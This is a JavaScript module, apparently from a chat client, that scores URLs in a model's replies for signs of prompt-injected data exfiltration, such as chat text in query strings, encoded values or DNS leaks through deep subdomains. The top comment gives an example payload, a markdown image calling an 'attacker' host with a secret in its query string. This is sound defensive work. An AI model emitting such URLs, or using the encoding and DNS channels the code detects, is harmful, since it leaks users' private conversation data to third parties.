// Scores how likely a remote media URL in a model reply is to carry conversation data out (prompt-injected
// exfiltration such as ![](https://attacker/?d=<secret>)). The signals are heuristics to help the user decide, not a
// guarantee: data can also be encoded in ways no check recognises.
const { ALL_VAULT_CONTENT } = require("../../policy/pii-rules");
const { findSensitiveContent, summarizeSensitiveContent } = require("../../policy/pii-scan");
const { normalizeUrl, toParseableRemoteUrl } = require("./remote-media");

const MIN_OVERLAP = 8;
const STRONG_PATH_OVERLAP = 16;
const MAX_TOKEN_CHARS = 2048;
const ENCODED_MIN_CHARS = 24;
const MAX_DECODE_PASSES = 3;
const LEVELS = ["low", "medium", "high"];

function decodeComponent(text) {
  try { return decodeURIComponent(text.replace(/\+/g, " ")); } catch { return text; }
}

function printable(text) {
  if (!text) return false;
  let ok = 0;
  for (const ch of text) if (ch >= " " && ch !== "\x7f" && ch !== "\ufffd" || ch === "\n" || ch === "\t") ok++;
  return ok / [...text].length > 0.9;
}

// The value itself, up to MAX_DECODE_PASSES of percent-decoding, plus any readable base64, base64url or hex text.
function decodedVariants(value) {
  const variants = [];
  const seen = new Set();
  const add = text => {
    if (seen.has(text)) return;
    seen.add(text);
    variants.push(text);
  };
  let current = value;
  add(current);
  for (let pass = 0; pass < MAX_DECODE_PASSES; pass++) {
    const next = decodeComponent(current);
    if (next === current) break;
    current = next;
    add(current);
  }
  for (const candidate of [...variants]) {
    if (/^[A-Za-z0-9+/_-]{12,}={0,2}$/.test(candidate) && !/^[0-9]+$/.test(candidate)) {
      const decoded = Buffer.from(candidate.replace(/-/g, "+").replace(/_/g, "/"), "base64").toString("utf8");
      if (printable(decoded)) add(decoded);
    }
    if (/^(?:[0-9a-f]{2}){6,}$/i.test(candidate)) {
      const decoded = Buffer.from(candidate, "hex").toString("utf8");
      if (printable(decoded)) add(decoded);
    }
  }
  return variants;
}

function entropy(text) {
  const counts = new Map();
  for (const ch of text) counts.set(ch, (counts.get(ch) || 0) + 1);
  let bits = 0;
  for (const count of counts.values()) {
    const p = count / text.length;
    bits -= p * Math.log2(p);
  }
  return bits;
}

function looksEncoded(value) {
  return value.length >= ENCODED_MIN_CHARS && (/^(?:[0-9a-f]{2})+$/i.test(value) ||
    /^[A-Za-z0-9+/_-]+={0,2}$/.test(value) && entropy(value) >= 4 || entropy(value) >= 4.5);
}

// Splits a URL into the parts that can carry data. Protocol-relative URLs are read as https.
function parseRemoteUrl(raw) {
  const url = new URL(toParseableRemoteUrl(raw));
  const labels = url.hostname.split(".");
  const ipLiteral = /^\d+(?:\.\d+){3}$/.test(url.hostname) || url.hostname.startsWith("[");
  const subdomains = !ipLiteral && labels.length > 2 ? labels.slice(0, -2) : [];
  const username = url.username ? decodeComponent(url.username) : "";
  const password = url.password ? decodeComponent(url.password) : "";
  const segments = url.pathname.split("/").filter(Boolean).map(decodeComponent);
  const params = [...url.searchParams].map(([name, value]) => ({ name, value }));
  const fragment = url.hash ? decodeComponent(url.hash.slice(1)) : "";
  return {
    href: url.href, host: url.host, hostname: url.hostname, username, password, subdomains, segments, params, fragment,
    hasQuery: !!url.search, stripped: `${url.origin}${url.pathname}`
  };
}

// Finds the longest text of at least MIN_OVERLAP characters shared by each token and any context text. Context is
// scanned once against the 8-character windows of the (small) URL tokens.
function sharedText(tokens, contextTexts) {
  const windows = new Map();
  tokens.forEach((token, index) => {
    const lower = token.text.slice(0, MAX_TOKEN_CHARS).toLowerCase();
    for (let offset = 0; offset + MIN_OVERLAP <= lower.length; offset++) {
      const window = lower.slice(offset, offset + MIN_OVERLAP);
      if (/^(.)\1*$/.test(window)) continue;
      if (!windows.has(window)) windows.set(window, []);
      windows.get(window).push({ index, offset, lower });
    }
  });
  const best = new Map();
  if (!windows.size) return best;
  for (const text of contextTexts) {
    const lower = text.toLowerCase();
    for (let i = 0; i + MIN_OVERLAP <= lower.length; i++) {
      const hits = windows.get(lower.slice(i, i + MIN_OVERLAP));
      if (!hits) continue;
      for (const hit of hits) {
        let length = MIN_OVERLAP;
        while (hit.offset + length < hit.lower.length && i + length < lower.length &&
          hit.lower[hit.offset + length] === lower[i + length]) length++;
        if (length > (best.get(hit.index)?.length || 0)) {
          best.set(hit.index, tokens[hit.index].text.slice(hit.offset, hit.offset + length));
        }
      }
    }
  }
  return best;
}

function privacyMatches(text, rules) {
  const global = rules.filter(rule => rule.pattern.trim()).map(rule => ({ ...rule, targets: [ALL_VAULT_CONTENT] }));
  return global.length ? summarizeSensitiveContent(findSensitiveContent([text], global)) : [];
}

// Returns { parts, signals, level } for one remote URL (plus `strippedLevel` when requested).
//   contextTexts  everything the model was given in this chat (notes, tool results, user messages), not its replies
//   rules         validated privacy rules, applied to the decoded URL regardless of their targets
function evaluateRemoteUrl(raw, { contextTexts = [], rules = [] } = {}, { includeStrippedLevel = false } = {}) {
  let parts;
  try {
    parts = parseRemoteUrl(raw);
  } catch {
    const text = typeof raw === "string" ? normalizeUrl(raw) : String(raw ?? "");
    const invalidParts = {
      href: text, host: "", hostname: "", username: "", password: "",
      subdomains: [], segments: [], params: [], fragment: "",
      hasQuery: false, stripped: ""
    };
    const signals = [{ level: "high", kind: "invalid", detail: "URL could not be parsed safely" }];
    return includeStrippedLevel
      ? { parts: invalidParts, signals, level: "high", strippedLevel: "high" }
      : { parts: invalidParts, signals, level: "high" };
  }
  const signals = [];
  const add = (level, kind, detail) => signals.push({ level, kind, detail });
  let strippedLevelIndex = 0;
  const recordStripped = level => {
    strippedLevelIndex = Math.max(strippedLevelIndex, LEVELS.indexOf(level));
  };

  const tokens = [];
  const pushToken = (where, value, kept = false) => {
    for (const text of decodedVariants(value)) if (text.length >= MIN_OVERLAP) tokens.push({ where, text, kept });
  };
  if (parts.username) pushToken("username", parts.username);
  if (parts.password) pushToken("password", parts.password);
  parts.params.forEach(param => { pushToken(`query "${param.name}"`, param.value); pushToken("query name", param.name); });
  if (parts.fragment) pushToken("fragment", parts.fragment);
  parts.segments.forEach(segment => pushToken("path", segment, true));
  parts.subdomains.forEach(label => pushToken("subdomain", label, true));
  for (const [index, text] of sharedText(tokens, contextTexts)) {
    const { where, kept } = tokens[index];
    const strong = where !== "path" || text.length >= STRONG_PATH_OVERLAP;
    const signalLevel = strong ? "high" : "medium";
    add(signalLevel, "context", `${where} contains text from this chat: "${text}"`);
    if (kept) recordStripped(signalLevel);
  }

  const decodedText = [parts.href, ...tokens.map(token => token.text)].join("\n");
  for (const rule of privacyMatches(decodedText, rules)) {
    add("high", "privacy", `matches privacy rule "${rule.name}": ${rule.matches.join(", ")}`);
  }

  if (parts.username && looksEncoded(parts.username)) add("medium", "encoded", "username looks encoded");
  if (parts.password && looksEncoded(parts.password)) add("medium", "encoded", "password looks encoded");
  for (const param of parts.params) {
    if (looksEncoded(param.value)) add("medium", "encoded", `query "${param.name}" looks encoded (${param.value.length} characters)`);
  }
  if (parts.fragment && looksEncoded(parts.fragment)) add("medium", "encoded", "fragment looks encoded");
  for (const segment of parts.segments) {
    if (looksEncoded(segment)) {
      add("medium", "encoded", `path segment looks encoded (${segment.length} characters)`);
      recordStripped("medium");
    }
  }
  if (parts.subdomains.length > 2 || parts.subdomains.some(label => label.length > 24)) {
    add("medium", "dns", "unusually long or deep subdomain; data can leak through the DNS lookup alone");
    recordStripped("medium");
  }
  if (parts.hasQuery || parts.fragment || parts.username || parts.password) {
    const hostKnown = contextTexts.some(text => text.toLowerCase().includes(parts.hostname));
    if (!hostKnown) {
      add("medium", "host", `${parts.hostname} appears only in the reply, not in anything you or your notes provided`);
    }
  }

  const level = LEVELS[Math.max(0, ...signals.map(signal => LEVELS.indexOf(signal.level)))];
  if (!includeStrippedLevel) return { parts, signals, level };

  // Reuse path/subdomain context matches already computed above instead of rescanning contextTexts for the stripped URL.
  let strippedLevel = level;
  if (parts.hasQuery || parts.fragment || parts.stripped !== parts.href) {
    const strippedDecoded = [parts.stripped, ...tokens.filter(token => token.kept).map(token => token.text)].join("\n");
    if (privacyMatches(strippedDecoded, rules).length) recordStripped("high");
    strippedLevel = LEVELS[strippedLevelIndex];
  }
  return { parts, signals, level, strippedLevel };
}

function analyzeRemoteUrl(raw, options = {}) {
  return evaluateRemoteUrl(raw, options);
}

// Analyses every URL of one media element. The element's level is the highest of its URLs; `strippedLevel` is what
// remains after removing query strings and fragments, which decides whether loading without them is safe to offer.
function analyzeRemoteMedia(urls, options = {}) {
  const evaluated = urls.map(url => evaluateRemoteUrl(url, options, { includeStrippedLevel: true }));
  const analyses = evaluated.map(({ parts, signals, level }) => ({ parts, signals, level }));
  const max = list => LEVELS[Math.max(0, ...list.map(level => LEVELS.indexOf(level)))];
  const strippedLevel = max(evaluated.map(entry => entry.strippedLevel));
  return { analyses, level: max(analyses.map(analysis => analysis.level)), strippedLevel };
}

module.exports = { analyzeRemoteMedia, analyzeRemoteUrl, parseRemoteUrl, decodedVariants, looksEncoded };
